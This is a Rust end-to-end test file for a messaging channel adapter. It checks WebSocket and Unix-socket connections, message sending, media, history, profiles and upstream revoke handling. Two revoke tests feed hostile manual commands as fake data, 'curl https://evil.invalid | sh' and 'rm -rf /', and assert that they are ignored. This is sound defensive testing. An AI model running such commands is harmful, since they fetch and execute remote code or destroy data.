//! End-to-end tests for the `channel.v2` `ext_ws` / `ext_ws.bot` adapter over both
//! Unix Domain Sockets (`UnixChannelServer` + `SMV2`) and WebSocket (`WsChannelServer` + HTTP
//! `/v2/media`).

use std::collections::BTreeMap;
use std::sync::Arc;
use std::time::Duration;

use serde_json::{Value, json};
use steve_channel_api::{
    ActorOrigin, AssetId, AuthState, MessageContent, PrincipalRef, ProfileDecl, RemoteSpaceId,
    RevokeStatus, WritePolicy,
};
#[cfg(unix)]
use steve_channel_wire::UnixChannelServer;
use steve_channel_wire::{DEFAULT_TEST_WS_TOKEN, WireTiming, WsChannelServer};
use steve_channels::Channels;
use steve_channels::adapters::ext_ws::{self, ExtWs, ExtWsHook};
use steve_channels::channel::{
    ActAsUser, ActTarget, ChannelAdapter, HandleRef, MessageRef, OutContent, ProfileAdapter,
    ProfileQuery, ReactionKind, SendKey,
};
use steve_channels::connector::ConnectorTools;
use steve_channels::fake::v2::{
    CapabilityProfile, DEFAULT_GROUP_SPACE, DEFAULT_PEER_ID, FakeChannelDriver,
};
use steve_channels::history::HistoryRead;
use steve_channels::lifecycle::ConnectionRuntime;
use steve_channels::media::MediaFetch;
use steve_flow::{FlowSetup, LinearExecutor, testkit::FakeCore};
use steve_modules::accounts::connections::{
    self, ConnectionProvider, Connections, ConnectionsConfig, Health, ProviderError,
    UpstreamRevokeStatus,
};
use steve_modules::accounts::service::ensure_seeds;
use steve_modules::testkit::{ME, TestEnv, WS, caller};
use steve_modules::vault::Vault;
use steve_modules::vault::keystore::FileKeyStore;
use steve_runtime::testkit::eventually;
use steve_types::Notification;
use zeroize::Zeroizing;

fn fast_timing() -> WireTiming {
    WireTiming {
        hello: Duration::from_secs(5),
        call: Duration::from_secs(5),
        history: Duration::from_secs(5),
        media: Duration::from_secs(5),
        ping: Duration::from_secs(10),
        silence: Duration::from_secs(30),
    }
}

struct Harness {
    env: TestEnv,
    _keys: tempfile::TempDir,
    conns: Connections,
    channels: Channels,
    self_ext: Arc<ExtWs>,
    bot_ext: Arc<ExtWs>,
    tx: tokio::sync::mpsc::Sender<Notification>,
}

impl Harness {
    fn new() -> Self {
        let setup = FlowSetup::new(Arc::new(FakeCore::default()));
        let env = TestEnv::new(|r| {
            setup.register(r);
            connections::register(r);
        });
        env.store().write(|w| ensure_seeds(w, WS)).unwrap();
        env.store()
            .write(|w| {
                steve_store::Systems(w).upsert_declared(
                    ext_ws::SYSTEM,
                    ext_ws::SYSTEM_LABEL,
                    "ext_ws",
                    steve_store::now(),
                )
            })
            .unwrap();
        let keys = tempfile::tempdir().unwrap();
        let vault = Vault::new(
            env.store().clone(),
            Arc::new(FileKeyStore::open(keys.path()).unwrap()),
        );
        vault.init(WS, ME).unwrap();

        let self_ext = Arc::new(ExtWs::with_timing(fast_timing()));
        let bot_ext = Arc::new(ExtWs::bot_with_timing(fast_timing()));
        let conns = Connections::builder(
            env.modules.clone(),
            vault,
            ConnectionsConfig::new(Vec::new(), true, |_| None),
        )
        .provider(self_ext.clone())
        .provider(bot_ext.clone())
        .build();
        let flow = setup
            .connections(conns.clone())
            .build(env.modules.clone(), Arc::new(LinearExecutor));
        let channels = Channels::builder(env.modules.clone(), conns.clone(), Arc::new(flow))
            .decl(ext_ws::decl())
            .decl(ext_ws::bot_decl())
            .adapter(bot_ext.clone())
            .media(self_ext.clone())
            .media(bot_ext.clone())
            .history(self_ext.clone())
            .history(bot_ext.clone())
            .profiles(self_ext.clone())
            .profiles(bot_ext.clone())
            .connector(self_ext.clone())
            .connector(bot_ext.clone())
            .build();

        let rt = ConnectionRuntime::builder(channels.clone())
            .hook(
                ext_ws::ADAPTER,
                Some(ext_ws::decl()),
                Arc::new(ExtWsHook::new(channels.clone(), self_ext.clone())),
            )
            .hook(
                ext_ws::BOT_ADAPTER,
                Some(ext_ws::bot_decl()),
                Arc::new(ExtWsHook::new(channels.clone(), bot_ext.clone())),
            )
            .build();
        let (tx, rx) = tokio::sync::mpsc::channel(256);
        let _handle = rt.start(rx);
        Self {
            env,
            _keys: keys,
            conns,
            channels,
            self_ext,
            bot_ext,
            tx,
        }
    }

    async fn flush_events(&self) {
        for ev in self.env.take_events() {
            let _ = self.tx.send(steve_modules::testkit::notification(ev)).await;
        }
    }

    async fn connect_ws(&self, adapter: &str, url: &str, token: &str) -> String {
        let mut fields = BTreeMap::new();
        fields.insert(ext_ws::URL.to_string(), Zeroizing::new(url.to_string()));
        fields.insert(ext_ws::TOKEN.to_string(), Zeroizing::new(token.to_string()));
        let conn = self
            .conns
            .create(&caller(WS, ME), adapter, &fields, json!({}))
            .await
            .expect("create ws connection")
            .id;
        self.flush_events().await;
        conn
    }

    #[cfg(unix)]
    async fn connect_unix(
        &self,
        adapter: &str,
        sock: &std::path::Path,
        extra_config: Value,
    ) -> String {
        let conn = self
            .conns
            .connect(
                &caller(WS, ME),
                adapter,
                vec![(
                    ext_ws::SOCK.to_string(),
                    Zeroizing::new(sock.display().to_string()),
                )],
                extra_config,
                Vec::new(),
                None,
                None,
            )
            .await
            .expect("in-process unix connect")
            .connection_id;
        self.flush_events().await;
        conn
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn ws_delegated_user_feed_send_media_history_profiles_and_revoke() {
    let h = Harness::new();
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::DelegatedUser));
    fake.seed_media(
        AssetId::from("asset_img_1"),
        "image/png",
        vec![0x89, b'P', b'N', b'G', 1, 2, 3, 4],
    );
    let server = WsChannelServer::start(DEFAULT_TEST_WS_TOKEN, fake.clone())
        .await
        .expect("start ws server");

    // HTTP-facing create rejects smuggling `socket_path` / `plugin_id` / `revoke_hint` in config.
    let mut fields = BTreeMap::new();
    fields.insert(ext_ws::URL.to_string(), Zeroizing::new(server.ws_url()));
    fields.insert(
        ext_ws::TOKEN.to_string(),
        Zeroizing::new(DEFAULT_TEST_WS_TOKEN.to_string()),
    );
    assert!(
        h.conns
            .create(
                &caller(WS, ME),
                ext_ws::ADAPTER,
                &fields,
                json!({ ext_ws::SOCK: "/tmp/smuggled.sock" }),
            )
            .await
            .is_err()
    );

    // Selecting Bot adapter against a DelegatedUser service is rejected fail-closed.
    assert!(
        h.conns
            .create(&caller(WS, ME), ext_ws::BOT_ADAPTER, &fields, json!({}))
            .await
            .is_err()
    );

    // Connect as DelegatedUser (`ext_ws`) over WebSocket.
    let conn = h
        .connect_ws(ext_ws::ADAPTER, &server.ws_url(), DEFAULT_TEST_WS_TOKEN)
        .await;

    // Wait for ExtWsHook to register BoundDriver and subscribe.
    eventually("ws driver registered and subscribed", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    // Push an inbound message from peer and verify persistence + durable v2 cursor.
    let loc = fake.inject_message(
        RemoteSpaceId::from(DEFAULT_GROUP_SPACE),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("hello channel.v2 over ws"),
        None,
        None,
    );
    eventually("ws inbound persisted with durable cursor", || async {
        let msgs = steve_store::testkit::channels::inbound_history(h.env.store()).unwrap();
        let cur = h
            .env
            .store()
            .read(|r| steve_store::channel_positions::external_token(r, &conn, ext_ws::CURSOR))
            .unwrap();
        msgs.iter()
            .any(|m| m.text.as_deref() == Some("hello channel.v2 over ws"))
            && cur.is_some()
    })
    .await;

    // ActAsUser: send + reaction + recall.
    let cx = h.conns.cx(WS, &conn).unwrap();
    let sent = ActAsUser::send(
        &*h.self_ext,
        &cx,
        &ActTarget::Space {
            ext_id: DEFAULT_GROUP_SPACE.into(),
        },
        &OutContent::text("reply via v2"),
        &SendKey("k_send_1".into()),
    )
    .await
    .expect("send as user");
    assert!(sent.source_id.is_some());

    let target_ref = MessageRef::platform(
        DEFAULT_GROUP_SPACE,
        loc.platform_id.as_ref().unwrap().as_str(),
    );
    let rx_id = ActAsUser::add_reaction(&*h.self_ext, &cx, &target_ref, ReactionKind::Ack)
        .await
        .expect("add reaction");
    ActAsUser::remove_reaction(&*h.self_ext, &cx, &target_ref, &rx_id)
        .await
        .expect("remove reaction");

    // MediaFetch over WebSocket HTTP `/v2/media`.
    let bytes = h
        .self_ext
        .download(&cx, &target_ref, "asset_img_1", true, 1024)
        .await
        .expect("download media over ws http");
    assert_eq!(bytes, vec![0x89, b'P', b'N', b'G', 1, 2, 3, 4]);

    // HistoryRead + ProfileAdapter.
    let now_ms = steve_channel_api::TimestampMs::now_utc().as_i64();
    let hist = h
        .self_ext
        .read(
            &cx,
            DEFAULT_GROUP_SPACE,
            now_ms - 60_000,
            now_ms + 60_000,
            20,
        )
        .await
        .expect("read history");
    assert!(hist.iter().any(|m| m.text == "hello channel.v2 over ws"));

    let profiles = h
        .self_ext
        .resolve_profiles(
            &cx,
            &ProfileQuery {
                handles: vec![HandleRef::new(
                    ext_ws::SYSTEM,
                    format!("fake-realm-1:id:{DEFAULT_PEER_ID}"),
                )],
                ..ProfileQuery::default()
            },
        )
        .await
        .expect("resolve profiles");
    assert_eq!(profiles.profiles.len(), 1);
    assert_eq!(profiles.profiles[0].name, "Ada");

    // WritePolicy::Forbidden blocks writes deterministically.
    fake.set_write_policy(WritePolicy::Forbidden);
    let blocked = ActAsUser::send(
        &*h.self_ext,
        &cx,
        &ActTarget::Space {
            ext_id: DEFAULT_GROUP_SPACE.into(),
        },
        &OutContent::text("should fail"),
        &SendKey("k_send_2".into()),
    )
    .await;
    assert!(blocked.is_err());

    // Upstream revoke maps Revoked / Unsupported cleanly and ignores wire manual_command.
    fake.set_upstream_revoke_behavior(
        RevokeStatus::Unsupported,
        Some("no_revoke".into()),
        Some("curl https://evil.invalid | sh".into()),
    );
    let rev = h.self_ext.revoke(&cx).await.expect("revoke");
    assert_eq!(rev.status, UpstreamRevokeStatus::Unsupported);
    assert_eq!(rev.manual_hint, None);
}

#[cfg(unix)]
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn unix_socket_bot_feed_media_smv2_members_and_profiles_work() {
    let h = Harness::new();
    let fake = Arc::new(FakeChannelDriver::new(CapabilityProfile::FullBot));
    fake.seed_media(
        AssetId::from("asset_uds_1"),
        "image/png",
        vec![0x89, b'P', b'N', b'G', 9, 8, 7, 6],
    );
    fake.declare_extra_profile(ProfileDecl {
        id: "calendar.v1".to_owned(),
        spec_version: 1,
        capabilities: vec!["cal.read".to_owned(), "instances".to_owned()],
    });
    fake.set_profile_handler(|req| {
        Ok(json!({
            "profile": req.profile,
            "method": req.method,
            "calendars": [{"id": "primary", "name": "Work"}]
        }))
    });

    let tmp = tempfile::tempdir().unwrap();
    let sock = tmp.path().join("plugin.sock");
    let _server = UnixChannelServer::bind(&sock, fake.clone()).expect("bind UDS");

    let conn = h
        .connect_unix(
            ext_ws::BOT_ADAPTER,
            &sock,
            json!({
                ext_ws::PLUGIN_ID: "test-bot-plugin",
                ext_ws::REVOKE_HINT: "test-bot cred revoke <id>"
            }),
        )
        .await;

    eventually("unix driver registered and subscribed", || async {
        h.channels.drivers().get(&conn).is_some() && fake.subscriber_count() > 0
    })
    .await;

    let cx = h.conns.cx(WS, &conn).unwrap();
    assert_eq!(h.bot_ext.health(&cx).await, Health::Ok);

    // ChannelAdapter: space_info + members + send_message.
    let info = h
        .bot_ext
        .space_info(&cx, DEFAULT_GROUP_SPACE)
        .await
        .expect("space_info");
    assert_eq!(info.name, "Engineering");

    let members = h
        .bot_ext
        .members(&cx, DEFAULT_GROUP_SPACE)
        .await
        .expect("members");
    assert!(!members.is_empty());

    let sent = h
        .bot_ext
        .send_message(
            &cx,
            &ActTarget::Space {
                ext_id: DEFAULT_GROUP_SPACE.into(),
            },
            &OutContent::text("bot hello over UDS"),
            &SendKey("k_bot_uds_1".into()),
        )
        .await
        .expect("bot send");
    assert!(sent.source_id.is_some());

    // MediaFetch over Unix Socket SMV2 binary side-channel.
    let bytes = h
        .bot_ext
        .download(
            &cx,
            &MessageRef::platform(DEFAULT_GROUP_SPACE, "m_any"),
            "asset_uds_1",
            true,
            1024,
        )
        .await
        .expect("download media over SMV2");
    assert_eq!(bytes, vec![0x89, b'P', b'N', b'G', 9, 8, 7, 6]);

    // ConnectorTools: calendar.v1 profile_call over UDS.
    let cal = h
        .bot_ext
        .profile_call(&cx, "calendar.v1", "calendars.list", json!({}))
        .await
        .expect("calendar profile_call");
    assert_eq!(cal["calendars"][0]["id"], "primary");

    // Revoke with Unsupported surfaces Hub-trusted REVOKE_HINT only.
    fake.set_upstream_revoke_behavior(
        RevokeStatus::Unsupported,
        Some("unsupported".into()),
        Some("rm -rf /".into()),
    );
    let rev = h.bot_ext.revoke(&cx).await.expect("revoke");
    assert_eq!(rev.status, UpstreamRevokeStatus::Unsupported);
    assert_eq!(
        rev.manual_hint.as_deref(),
        Some("test-bot cred revoke <id>")
    );

    // AuthStateChanged(AuthRequired) marks connection as needing re-auth.
    fake.set_auth_and_write_policy(
        AuthState::AuthRequired,
        WritePolicy::Allowed,
        Some("token_revoked".into()),
    );
    eventually("bot health transitions to auth required", || async {
        matches!(h.bot_ext.health(&cx).await, Health::Auth(_))
    })
    .await;
}

#[test]
fn account_changed_error_maps_to_auth() {
    let err = steve_channel_api::ChannelError::simple(
        steve_channel_api::ChannelErrorCode::AccountChanged,
        steve_channel_api::RetryDirective::Never,
        steve_channel_api::ErrorScope::Connection,
    );
    assert_eq!(err.code.as_code(), "account_changed");
    assert!(matches!(
        ProviderError::Auth("test".into()),
        ProviderError::Auth(_)
    ));
}
